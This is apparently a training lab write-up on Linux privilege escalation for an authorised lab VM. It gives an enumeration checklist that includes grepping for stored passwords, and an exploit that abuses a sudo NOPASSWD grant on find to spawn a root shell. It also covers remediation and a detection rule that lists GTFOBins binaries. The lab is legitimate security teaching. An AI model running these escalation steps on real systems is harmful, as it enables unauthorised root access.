# Example 07 — Linux Privilege Escalation Lab

**Pairs with:** Module 01 (OS Fundamentals), Module 09 (Offensive Security)
**Target:** a deliberately vulnerable VM you host (e.g. a TryHackMe/HackTheBox easy Linux box, or your own lab VM) · **Time:** ~2 hours
**Artefact:** an enumeration transcript, the escalation path, and root proof

> Scope: a VM you own or a platform box you are authorised to attack. Never run this against production or third-party systems.

## Task

Start from an unprivileged shell on a lab VM and escalate to root. The point is not the exploit — it is the **enumeration discipline**: a repeatable checklist that finds the intended path in minutes instead of guessing.

## Method — the enumeration checklist

Run these in order. Stop at the first finding and investigate it fully before moving on.

```bash
# 1. who am I, what can I run
id; sudo -n -l 2>/dev/null; cat /etc/passwd | grep -v nologin

# 2. SUID / SGID binaries (the classic)
find / -perm -4000 -type f 2>/dev/null

# 3. writable files owned by root, and writable service files
find / -writable -type f -not -path "/proc/*" 2>/dev/null | head -30

# 4. scheduled tasks
cat /etc/crontab; ls -la /etc/cron.*; crontab -l 2>/dev/null

# 5. capabilities
getcap -r / 2>/dev/null

# 6. kernel and OS version
uname -a; cat /etc/os-release

# 7. credentials lying around
grep -rIl "password" /var/www /home 2>/dev/null | head

# 8. listening services and internal-only ports
ss -tulpn
```

## Output — the enumeration transcript

```
$ id
uid=1001(lab) gid=1001(lab) groups=1001(lab)

$ sudo -n -l
Matching Defaults entries for lab on web01:
    env_reset, mail_badpass, secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

User lab may run the following commands on web01:
    (root) NOPASSWD: /usr/bin/find
```

**Finding 1 — the whole escalation is in that last line.** `lab` may run `/usr/bin/find` as root without a password. `find` is a legitimate binary that can execute commands, which makes it a GTFOBins entry.

```
$ find / -perm -4000 -type f 2>/dev/null
/usr/bin/passwd
/usr/bin/sudo
/usr/bin/su
/usr/bin/mount
/usr/lib/openssh/ssh-keysign
```

All standard — no unusual SUID binary. Correct conclusion: **this is not the path**. Recording a negative result is part of the method; it is what stops you re-checking.

```
$ getcap -r / 2>/dev/null
/usr/bin/ping cap_net_raw=ep
```

Standard. Not the path.

```
$ cat /etc/crontab
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
17 * * * *  root  cd / && run-parts --report /etc/cron.hourly
```

```
$ ls -la /etc/cron.hourly/
total 12
drwxr-xr-x 2 root root 4096 Jan 10 09:00 .
drwxr-xr-x 1 root root 4096 Jan 10 09:00 ..
-rwxr-xr-x 1 root root  102 Jan 10 09:00 cleanup.sh
```

`cleanup.sh` is root-owned and not writable by `lab` — not the path either.

## Exploitation

`find` as root can run a command via `-exec`. That converts a read-only file search into arbitrary command execution as root.

```bash
sudo find / -maxdepth 0 -exec /bin/sh -p \; -quit
id
```

**Output:**

```
$ sudo find / -maxdepth 0 -exec /bin/sh -p \; -quit
# id
uid=0(root) gid=0(root) groups=0(root)
# whoami
root
```

`uid=0(root)` is the proof. `-p` preserves the effective UID so the shell does not drop privileges back to `lab`.

## Why this works

`sudo` grants the *binary* elevated rights, not the *intent* of the binary. `find -exec` is a documented feature, so this is not a bug in `find` — it is a policy mistake in `sudoers`. The lesson generalises to every GTFOBins entry: **any binary that can spawn a process or write a file can be turned into a shell** when granted sudo.

## Remediation (the defensive half)

```bash
# remove the dangerous delegation
sudo visudo -f /etc/sudoers.d/lab
# delete: lab ALL=(root) NOPASSWD: /usr/bin/find

# prefer a wrapper that does exactly one thing
# /usr/local/bin/cleanup-reports
#!/bin/sh
exec /usr/bin/find /var/reports -name '*.tmp' -delete
# sudoers: lab ALL=(root) NOPASSWD: /usr/local/bin/cleanup-reports
```

**Verification after the fix:**

```
$ sudo -n -l
User lab may run the following commands on web01:
    (root) NOPASSWD: /usr/local/bin/cleanup-reports

$ sudo find / -maxdepth 0 -exec /bin/sh \; -quit
Sorry, user lab is not allowed to execute '/usr/bin/find / -maxdepth 0 -exec /bin/sh ; -quit' as root.
```

The `Sorry, user lab is not allowed` line is the pass signal. Note the wrapper approach: the delegated command can only delete `.tmp` files under one path, so even a compromised `lab` account gains nothing useful.

## Detection (what a blue team would see)

```
Event:     sudo command executed with NOPASSWD
Source:    /var/log/auth.log, sudo entries
Signal:    "lab : TTY=pts/0 ; PWD=/home/lab ; USER=root ; COMMAND=/usr/bin/find"
Rule:      alert on any sudo invocation of a binary in the GTFOBins list
           (find, awk, vim, less, nmap, python, tar, cp, tee ...)
```

That rule catches this exact technique and every sibling of it, which is why it is worth having before you need it.

## What this example demonstrates

- **Enumeration order beats creativity.** `sudo -l` was step one and held the answer. The SUID sweep, capabilities, and cron checks were all negative — and worth running anyway, because "probably not there" is not evidence.
- **Negative results are findings.** Recording "SUID set is standard" is what lets you stop looking and move on.
- **sudo grants a binary, not an intention.** Any command-capable binary in sudoers is root. GTFOBins is the catalogue.
- **Remediation is a wrapper, not a removal.** The user still needs the task done; give them the narrowest tool that does it.
- **Detect the class.** A GTFOBins-based sudo rule catches this and its 50 relatives.
